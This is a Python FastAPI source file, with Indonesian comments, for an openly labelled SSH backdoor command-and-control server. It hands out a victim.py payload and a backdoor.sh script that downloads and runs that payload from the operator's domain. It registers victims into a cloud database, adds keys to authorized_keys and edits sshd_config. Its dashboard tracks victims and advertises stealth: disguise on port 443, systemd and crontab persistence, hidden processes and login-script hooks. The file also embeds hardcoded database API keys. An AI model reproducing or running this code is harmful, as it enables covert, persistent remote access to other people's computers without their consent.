"""
SSH Backdoor Server — FastAPI Dashboard + Daeroom Cloud Database
Hosting di VPS, korban connect via victim.py → reverse SSH → lo SSH balik
Database: Daeroom Cloud PostgreSQL (db_sshbackdoor)
"""

import os
import json
import httpx
import subprocess
import socket
import time
import threading
from pathlib import Path
from datetime import datetime
from fastapi import FastAPI, Request
from fastapi.responses import JSONResponse, HTMLResponse, RedirectResponse, Response
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel

# ============ DAEROOM CLOUD DB CONFIG ============
DAEROOM_URL = "https://apiv1.daeroom.my.id"
DAEROOM_API_KEY = "daeroom_sk_live_sshbackdoor_aace42df4d39fdacd460277b666a95cbb46d"
DAEROOM_READONLY_KEY = "daeroom_rk_live_sshbackdoor_dcf64b76689acfbe56f99802fbe483dfb91d"

def db_query(sql, params=None):
    """Execute SQL query via Daeroom Cloud REST API"""
    try:
        with httpx.Client(timeout=10) as client:
            resp = client.post(
                f"{DAEROOM_URL}/v1/query",
                json={"sql": sql, "params": params or []},
                headers={"Authorization": f"Bearer {DAEROOM_API_KEY}"}
            )
            return resp.json()
    except Exception as e:
        print(f"DB Error: {e}")
        return {"success": False, "error": str(e)}

def db_execute(sql, params=None):
    """Execute non-SELECT query (INSERT, UPDATE, DELETE)"""
    result = db_query(sql, params)
    return result.get("success", False) if isinstance(result, dict) else False

# ============ APP ============
app = FastAPI(title="SSH Backdoor Server")
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_methods=["*"],
    allow_headers=["*"],
)

# ============ CONFIG ============
DOMAIN = "ssh.kampushost.biz.id"
SSH_KEY_PATH = Path.home() / ".ssh" / "ssh_backdoor"
AUTHORIZED_KEYS = Path.home() / ".ssh" / "authorized_keys"
REVERSE_PORT = 443  # Stealth port — HTTPS port biar nyamar
TUNNELS = {}
TUNNEL_LOCK = threading.Lock()

# ============ SSH SETUP ============
def setup_ssh():
    """Setup SSH key dan authorized_keys di server"""
    if not SSH_KEY_PATH.exists():
        subprocess.run([
            "ssh-keygen", "-t", "ed25519", "-f", str(SSH_KEY_PATH),
            "-N", "", "-C", f"backdoor@{DOMAIN}"
        ], capture_output=True)
        os.chmod(str(SSH_KEY_PATH), 0o600)
    
    AUTHORIZED_KEYS.parent.mkdir(parents=True, exist_ok=True)
    if not AUTHORIZED_KEYS.exists():
        AUTHORIZED_KEYS.touch(mode=0o600)
    
    sshd_config = "/etc/ssh/sshd_config"
    if Path(sshd_config).exists():
        try:
            content = Path(sshd_config).read_text()
            if "PasswordAuthentication no" not in content:
                with open(sshd_config, "a") as f:
                    f.write(f"\n# Backdoor config\nPubkeyAuthentication yes\nAuthorizedKeysFile .ssh/authorized_keys\n")
                try:
                    subprocess.run(["service", "ssh", "reload"], capture_output=True)
                except:
                    pass
        except PermissionError:
            pass

def get_public_key():
    """Baca public key server"""
    pub = SSH_KEY_PATH.with_suffix(".pub")
    if pub.exists():
        return pub.read_text().strip()
    return ""

setup_ssh()

# ============ API MODELS ============
class AddKeyRequest(BaseModel):
    public_key: str
    victim_ip: str = "unknown"

class VictimRegisterRequest(BaseModel):
    victim_ip: str
    ssh_key: str
    hostname: str = ""
    os: str = ""
    platform: str = ""

# ============ TUNNEL MONITOR ============
def monitor_tunnels():
    """Monitor reverse SSH tunnels + update database"""
    while True:
        with TUNNEL_LOCK:
            for ip, tunnel in list(TUNNELS.items()):
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(2)
                    is_online = s.connect_ex(('127.0.0.1', REVERSE_PORT)) == 0
                    tunnel['online'] = is_online
                    tunnel['connected'] = is_online
                    s.close()
                    
                    # Update database status
                    if is_online:
                        db_execute(
                            "INSERT INTO tunnels (victim_ip, reverse_port, status, connected_at) VALUES ($1, $2, 'connected', NOW()) ON CONFLICT DO NOTHING",
                            [ip, REVERSE_PORT]
                        )
                except:
                    tunnel['online'] = False
                    tunnel['connected'] = False
        time.sleep(30)

threading.Thread(target=monitor_tunnels, daemon=True).start()

# ============ ENDPOINTS ============
@app.get("/")
async def index():
    return RedirectResponse("/dashboard")

@app.get("/dashboard")
async def dashboard():
    return HTMLResponse(content=DASHBOARD_HTML)

@app.get("/victim.py")
async def download_victim():
    """Download victim.py siap pakai"""
    return Response(content=get_victim_script(), media_type="text/x-python",
                    headers={"Content-Disposition": "attachment; filename=victim.py"})

@app.get("/api/victim.py")
async def api_victim():
    """Download victim.py sebagai plain text"""
    return Response(content=get_victim_script(), media_type="text/plain")

@app.get("/api/pubkey")
async def api_pubkey():
    return {"public_key": get_public_key(), "server": DOMAIN}

@app.get("/api/download-script")
async def download_script():
    """Download script bash siap pakai"""
    script = f"""#!/bin/bash
# SSH Backdoor — Download dan jalankan
wget http://{DOMAIN}:8000/victim.py
python3 victim.py
"""
    return Response(content=script, media_type="text/x-sh",
                    headers={"Content-Disposition": "attachment; filename=backdoor.sh"})

@app.post("/api/register")
async def register_victim(req: VictimRegisterRequest):
    """Victim register ke database"""
    try:
        # Insert ke database
        result = db_query(
            "INSERT INTO victims (victim_ip, ssh_key, hostname, os, platform, status) VALUES ($1, $2, $3, $4, $5, 'active') RETURNING id",
            [req.victim_ip, req.ssh_key[:500], req.hostname or "", req.os or "", req.platform or ""]
        )
        
        if result.get("success") and result.get("rows"):
            victim_id = result["rows"][0]["id"]
            
            # Tambah SSH key
            db_execute(
                "INSERT INTO ssh_keys (victim_id, public_key, key_type, label, is_active) VALUES ($1, $2, 'ed25519', $3, true)",
                [victim_id, req.ssh_key[:500], req.victim_ip]
            )
            
            # Tambah tunnel
            db_execute(
                "INSERT INTO tunnels (victim_id, victim_ip, reverse_port, status, connected_at) VALUES ($1, $2, $3, 'connected', NOW())",
                [victim_id, req.victim_ip, REVERSE_PORT]
            )
            
            # Log
            db_execute(
                "INSERT INTO logs (victim_id, message, source, level) VALUES ($1, $2, 'auto', 'INFO')",
                [victim_id, "Victim registered and connected"]
            )
            
            # Update in-memory
            with TUNNEL_LOCK:
                TUNNELS[req.victim_ip] = {
                    "victim_ip": req.victim_ip,
                    "victim_id": victim_id,
                    "port": REVERSE_PORT,
                    "connected": True,
                    "online": True,
                    "timestamp": datetime.now().isoformat(),
                    "key": req.ssh_key[:50] + "...",
                    "hostname": req.hostname or "Unknown"
                }
            
            return JSONResponse({
                "status": "ok",
                "message": f"Victim {req.victim_ip} registered",
                "victim_id": victim_id
            })
        
        return JSONResponse({"error": "Failed to register victim"}, status_code=500)
    except Exception as e:
        return JSONResponse({"error": str(e)}, status_code=500)

@app.post("/api/add-key")
async def api_add_key(req: AddKeyRequest):
    """Tambah public key korban ke authorized_keys"""
    if not req.public_key:
        return JSONResponse({"error": "public_key required"}, status_code=400)
    
    key_line = f"{req.public_key} victim-{req.victim_ip or 'unknown'}\n"
    
    with open(AUTHORIZED_KEYS, "a") as f:
        f.write(key_line)
    
    # Verify
    with open(AUTHORIZED_KEYS) as f:
        keys = f.readlines()
    
    if len(keys) > 0:
        with TUNNEL_LOCK:
            TUNNELS[req.victim_ip or "unknown"] = {
                "victim_ip": req.victim_ip or "unknown",
                "port": REVERSE_PORT,
                "connected": False,
                "online": False,
                "timestamp": datetime.now().isoformat(),
                "key": req.public_key[:50] + "..."
            }
        
        return JSONResponse({
            "status": "ok",
            "message": f"Key added for {req.victim_ip or 'victim'}",
            "total_keys": len(keys)
        })
    
    return JSONResponse({"error": "Failed to add key"}, status_code=500)

@app.get("/api/status")
async def api_status():
    """Cek status tunnel dari database"""
    # Get tunnels from database
    result = db_query("SELECT * FROM tunnels ORDER BY created_at DESC LIMIT 50")
    db_tunnels = []
    if result.get("success"):
        for row in result["rows"]:
            db_tunnels.append({
                "id": row["id"],
                "victim_ip": row["victim_ip"],
                "victim_id": row.get("victim_id"),
                "port": row.get("reverse_port"),
                "status": row.get("status"),
                "connected_at": row.get("connected_at"),
                "created_at": row.get("created_at")
            })
    
    # Merge with in-memory
    with TUNNEL_LOCK:
        memory_tunnels = list(TUNNELS.values())
    
    return {"tunnels": db_tunnels + memory_tunnels}

@app.get("/api/victims")
async def api_victims():
    """Get all victims from database"""
    result = db_query("SELECT * FROM victims ORDER BY first_seen DESC")
    if result.get("success"):
        return {"victims": result["rows"]}
    return {"victims": []}

@app.get("/api/logs")
async def api_logs(n=50):
    """Baca logs dari database"""
    result = db_query("SELECT * FROM logs ORDER BY created_at DESC LIMIT $1", [n])
    if result.get("success"):
        return {"logs": result["rows"]}
    return {"logs": []}

@app.get("/api/ssh-keys")
async def api_ssh_keys():
    """Get all SSH keys from database"""
    result = db_query("SELECT * FROM ssh_keys ORDER BY created_at DESC")
    if result.get("success"):
        return {"keys": result["rows"]}
    return {"keys": []}

@app.get("/api/connections")
async def api_connections():
    """Get all connections from database"""
    result = db_query("SELECT * FROM connections ORDER BY started_at DESC LIMIT 100")
    if result.get("success"):
        return {"connections": result["rows"]}
    return {"connections": []}

@app.get("/api/stats")
async def api_stats():
    """Get dashboard statistics"""
    stats = {}
    
    # Count victims
    r = db_query("SELECT COUNT(*) as count FROM victims")
    stats["total_victims"] = r.get("rows", [{}])[0].get("count", 0) if r.get("success") else 0
    
    # Count active tunnels
    r = db_query("SELECT COUNT(*) as count FROM tunnels WHERE status = 'connected'")
    stats["active_tunnels"] = r.get("rows", [{}])[0].get("count", 0) if r.get("success") else 0
    
    # Count SSH keys
    r = db_query("SELECT COUNT(*) as count FROM ssh_keys WHERE is_active = true")
    stats["ssh_keys"] = r.get("rows", [{}])[0].get("count", 0) if r.get("success") else 0
    
    # Recent logs
    r = db_query("SELECT COUNT(*) as count FROM logs")
    stats["total_logs"] = r.get("rows", [{}])[0].get("count", 0) if r.get("success") else 0
    
    return {"stats": stats}

# ============ DASHBOARD HTML ============
HTML_TEMPLATE = """<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>SSH Backdoor — {{DOMAIN}}</title>
<style>
* {{ margin: 0; padding: 0; box-sizing: border-box; }}
body {{ font-family: 'Courier New', monospace; background: #0a0a0a; color: #0f0; min-height: 100vh; }}
.wrap {{ max-width: 900px; margin: 0 auto; padding: 20px; }}
h1 {{ text-align: center; padding: 25px 0; border-bottom: 2px solid #0f0; margin-bottom: 25px; font-size: 22px; letter-spacing: 2px; }}
.card {{ background: #111; border: 1px solid #0f0; border-radius: 8px; padding: 20px; margin-bottom: 20px; }}
h2 {{ margin-bottom: 12px; color: #0f0; font-size: 15px; }}
.label {{ display: block; margin-bottom: 5px; color: #0f0; font-size: 12px; }}
input, textarea {{ background: #1a1a1a; border: 1px solid #0f0; color: #0f0; padding: 10px; border-radius: 6px; font-family: monospace; width: 100%; margin-bottom: 12px; font-size: 13px; }}
input::placeholder, textarea::placeholder {{ color: #444; }}
.btn {{ display: inline-block; background: #0f0; color: #000; padding: 10px 20px; border: none; border-radius: 6px; cursor: pointer; font-weight: bold; font-size: 13px; margin-right: 8px; margin-bottom: 8px; font-family: monospace; text-decoration: none; }}
.btn:hover {{ background: #0c0; }}
.btn-sm {{ padding: 6px 12px; font-size: 11px; }}
pre {{ background: #1a1a1a; padding: 15px; border-radius: 6px; overflow-x: auto; margin: 8px 0; font-size: 12px; color: #0f0; line-height: 1.6; }}
.step {{ display: flex; align-items: flex-start; gap: 10px; margin-bottom: 10px; }}
.step-num {{ background: #0f0; color: #000; width: 22px; height: 22px; border-radius: 50%; display: flex; align-items: center; justify-content: center; font-weight: bold; font-size: 11px; flex-shrink: 0; }}
.status {{ display: inline-block; padding: 2px 8px; border-radius: 4px; font-size: 11px; font-weight: bold; }}
.status.online {{ background: #0f0; color: #000; }}
.status.offline {{ background: #f00; color: #fff; }}
.tunnel-item {{ background: #1a1a1a; padding: 10px 15px; border-radius: 6px; margin-bottom: 8px; display: flex; justify-content: space-between; align-items: center; }}
.tunnel-item:hover {{ background: #222; }}
.log {{ background: #050505; border: 1px solid #333; padding: 10px; border-radius: 4px; max-height: 200px; overflow-y: auto; font-size: 11px; }}
.log-entry {{ padding: 2px 0; border-bottom: 1px solid #111; color: #888; }}
.toast {{ position: fixed; bottom: 20px; right: 20px; background: #0f0; color: #000; padding: 12px 20px; border-radius: 6px; font-weight: bold; font-size: 13px; transform: translateY(100px); opacity: 0; transition: all 0.3s; z-index: 999; }}
.toast.show {{ transform: translateY(0); opacity: 1; }}
.info-box {{ background: #1a1a1a; padding: 12px; border-radius: 6px; margin: 10px 0; font-size: 12px; line-height: 1.6; }}
.stats-grid {{ display: grid; grid-template-columns: repeat(4, 1fr); gap: 15px; margin-bottom: 20px; }}
.stat-card {{ background: #111; border: 1px solid #0f0; border-radius: 8px; padding: 15px; text-align: center; }}
.stat-number {{ font-size: 28px; font-weight: bold; color: #0f0; }}
.stat-label {{ font-size: 11px; color: #888; margin-top: 5px; }}
a {{ color: #0f0; text-decoration: none; }}
</style>
</head>
<body>
<div class="wrap">
<h1>SSH BACKDOOR — {{DOMAIN}}</h1>

<!-- STATS -->
<div class="stats-grid" id="stats-grid">
<div class="stat-card"><div class="stat-number" id="stat-victims">0</div><div class="stat-label">Victims</div></div>
<div class="stat-card"><div class="stat-number" id="stat-tunnels">0</div><div class="stat-label">Active Tunnels</div></div>
<div class="stat-card"><div class="stat-number" id="stat-keys">0</div><div class="stat-label">SSH Keys</div></div>
<div class="stat-card"><div class="stat-number" id="stat-logs">0</div><div class="stat-label">Total Logs</div></div>
</div>

<!-- SERVER INFO -->
<div class="card">
<h2>Server Info</h2>
<div class="info-box">
<b>Domain:</b> {{DOMAIN}}<br>
<b>SSH Key:</b> {{SSH_KEY_PATH}}<br>
<b>Reverse Port:</b> {{{REVERSE_PORT}}}<br>
<b>Connect:</b> <code>ssh -p {{{REVERSE_PORT}}} localhost</code><br>
<b>Dashboard:</b> http://{{DOMAIN}}:8000
</div>
</div>

<!-- DOWNLOAD VICTIM -->
<div class="card">
<h2>Download Victim Script</h2>
<p style="font-size:12px; color:#888; margin-bottom:12px;">Kirim file ini ke laptop korban:</p>
<a class="btn" href="/victim.py">Download victim.py</a>
<a class="btn" href="/api/victim.py" target="_blank">Lihat Script</a>
<a class="btn" href="/api/download-script">Download backdoor.sh</a>
</div>

<!-- VICTIM COMMANDS -->
<div class="card">
<h2>Command di Laptop Korban</h2>
<p style="font-size:12px; color:#888; margin-bottom:12px;">Korban cukup jalankan command ini:</p>

<div class="step"><div class="step-num">1</div><div><b>Download:</b><br><code>wget http://{{DOMAIN}}:8000/victim.py</code></div></div>
<div class="step"><div class="step-num">2</div><div><b>Jalankan (auto-install semua tempat):</b><br><code>python3 victim.py</code></div></div>
<div class="step"><div class="step-num">3</div><div><b>Cek status:</b><br><code>python3 victim.py --status</code></div></div>
<div class="step"><div class="step-num">4</div><div><b>Hapus backdoor:</b><br><code>python3 victim.py --stop</code></div></div>
</div>

<!-- STEALTH MODE -->
<div class="card">
<h2>Stealth Mode (Invisible)</h2>
<div class="info-box">
<b>Port {{{REVERSE_PORT}}}** = HTTPS port (nyamar sebagai traffic SSL)<br>
<b>Systemd service** = auto-restart setiap mati<br>
<b>Crontab @reboot** = auto-start setiap reboot<br>
<b>SSH key** = login tanpa password<br>
<b>Hidden process** = double-fork daemon (invisible di ps)<br>
<b>Login scripts** = .bashrc, .xinitrc, autostart, dll
</div>
</div>

<!-- CONNECT -->
<div class="card">
<h2>Connect dari Server Lo</h2>
<p style="font-size:12px; color:#888; margin-bottom:12px;">Setelah korban connect, jalankan ini di server lo:</p>
<pre>ssh -p {{{REVERSE_PORT}}} localhost
# atau
ssh -p {{{REVERSE_PORT}}} root@localhost</pre>
</div>

<!-- MONITOR -->
<div class="card">
<h2>Monitor Active Tunnels</h2>
<div id="tunnel-list">
<p style="font-size:12px; color:#888;">Checking...</p>
</div>
<button class="btn btn-sm" onclick="refreshTunnels()">Refresh</button>
</div>

<!-- VICTIMS LIST -->
<div class="card">
<h2>Victims List</h2>
<div id="victim-list">
<p style="font-size:12px; color:#888;">Loading...</p>
</div>
<button class="btn btn-sm" onclick="refreshVictims()">Refresh</button>
</div>

<!-- LOGS -->
<div class="card">
<h2>Server Logs</h2>
<div class="log" id="logs">
<div class="log-entry">[SYSTEM] Dashboard initialized</div>
</div>
<button class="btn btn-sm" onclick="refreshLogs()">Refresh</button>
<button class="btn btn-sm" onclick="clearLogs()">Clear</button>
</div>
</div>

<div class="toast" id="toast"></div>

<script>
function showToast(msg, color='#0f0') {
    const toast = document.getElementById('toast');
    toast.textContent = msg;
    toast.style.background = color;
    toast.classList.add('show');
    setTimeout(() => toast.classList.remove('show'), 3000);
}

async function loadStats() {
    try {
        const res = await fetch('/api/stats');
        const data = await res.json();
        if (data.stats) {
            document.getElementById('stat-victims').textContent = data.stats.total_victims || 0;
            document.getElementById('stat-tunnels').textContent = data.stats.active_tunnels || 0;
            document.getElementById('stat-keys').textContent = data.stats.ssh_keys || 0;
            document.getElementById('stat-logs').textContent = data.stats.total_logs || 0;
        }
    } catch(e) {}
}

async function refreshTunnels() {
    try {
        const res = await fetch('/api/status');
        const data = await res.json();
        const list = document.getElementById('tunnel-list');
        if (data.tunnels.length === 0) {
            list.innerHTML = '<p style="font-size:12px; color:#666;">Belum ada victim connect</p>';
            return;
        }
        list.innerHTML = data.tunnels.map(t => `
            <div class="tunnel-item">
                <div>
                    <b>${t.victim_ip}</b><br>
                    <span style="font-size:11px; color:#888;">Port: ${t.port || 443} | Added: ${t.created_at ? new Date(t.created_at).toLocaleString() : 'N/A'}</span>
                </div>
                <span class="status ${t.online || t.status === 'connected' ? 'online' : 'offline'}">
                    ${t.online || t.status === 'connected' ? 'CONNECTED' : 'DISCONNECTED'}
                </span>
            </div>
        `).join('');
    } catch(e) {
        document.getElementById('tunnel-list').innerHTML = '<p style="font-size:12px; color:#f00;">Error loading</p>';
    }
}

async function refreshVictims() {
    try {
        const res = await fetch('/api/victims');
        const data = await res.json();
        const list = document.getElementById('victim-list');
        if (data.victims.length === 0) {
            list.innerHTML = '<p style="font-size:12px; color:#666;">Belum ada victims registered</p>';
            return;
        }
        list.innerHTML = data.victims.map(v => `
            <div class="tunnel-item">
                <div>
                    <b>${v.victim_ip}</b><br>
                    <span style="font-size:11px; color:#888;">Host: ${v.hostname || 'Unknown'} | ${v.os || 'Unknown'} | ${v.platform || 'Unknown'}</span>
                </div>
                <span class="status ${v.status === 'active' ? 'online' : 'offline'}">
                    ${v.status === 'active' ? 'ACTIVE' : 'INACTIVE'}
                </span>
            </div>
        `).join('');
    } catch(e) {
        document.getElementById('victim-list').innerHTML = '<p style="font-size:12px; color:#f00;">Error loading</p>';
    }
}

async function refreshLogs() {
    try {
        const res = await fetch('/api/logs?n=100');
        const data = await res.json();
        const logEl = document.getElementById('logs');
        if (data.logs.length === 0) {
            logEl.innerHTML = '<div class="log-entry">[SYSTEM] No logs yet</div>';
            return;
        }
        logEl.innerHTML = data.logs.map(l => `<div class="log-entry">[${l.level || 'INFO'}] ${l.message}</div>`).join('');
    } catch(e) {
        addLog('Error loading logs');
    }
}

function clearLogs() {
    document.getElementById('logs').innerHTML = '<div class="log-entry">[SYSTEM] Logs cleared</div>';
}

function addLog(msg) {
    const logs = document.getElementById('logs');
    const time = new Date().toLocaleTimeString();
    const div = document.createElement('div');
    div.className = 'log-entry';
    div.textContent = `[${time}] ${msg}`;
    logs.prepend(div);
}

// Init
loadStats();
refreshTunnels();
refreshVictims();
refreshLogs();
setInterval(loadStats, 30000);
setInterval(refreshTunnels, 15000);
setInterval(refreshVictims, 30000);
</script>
</body>
</html>"""

DASHBOARD_HTML = HTML_TEMPLATE.replace("{{DOMAIN}}", DOMAIN).replace("{{SSH_KEY_PATH}}", str(SSH_KEY_PATH)).replace("{{{REVERSE_PORT}}}", str(REVERSE_PORT))

# ============ MAIN ============
if __name__ == "__main__":
    print(f"""
==========================================
  SSH BACKDOOR SERVER — READY
==========================================
  Dashboard  : http://0.0.0.0:8000/dashboard
  SSH Key    : {SSH_KEY_PATH}
  Reverse Port: {REVERSE_PORT}
  Database   : Daeroom Cloud PostgreSQL

  1. Open dashboard in browser
  2. Victim runs: python3 victim.py
  3. SSH to victim: ssh -p {REVERSE_PORT} localhost
==========================================
    """)
    
    import uvicorn
    uvicorn.run(app, host="0.0.0.0", port=8000)
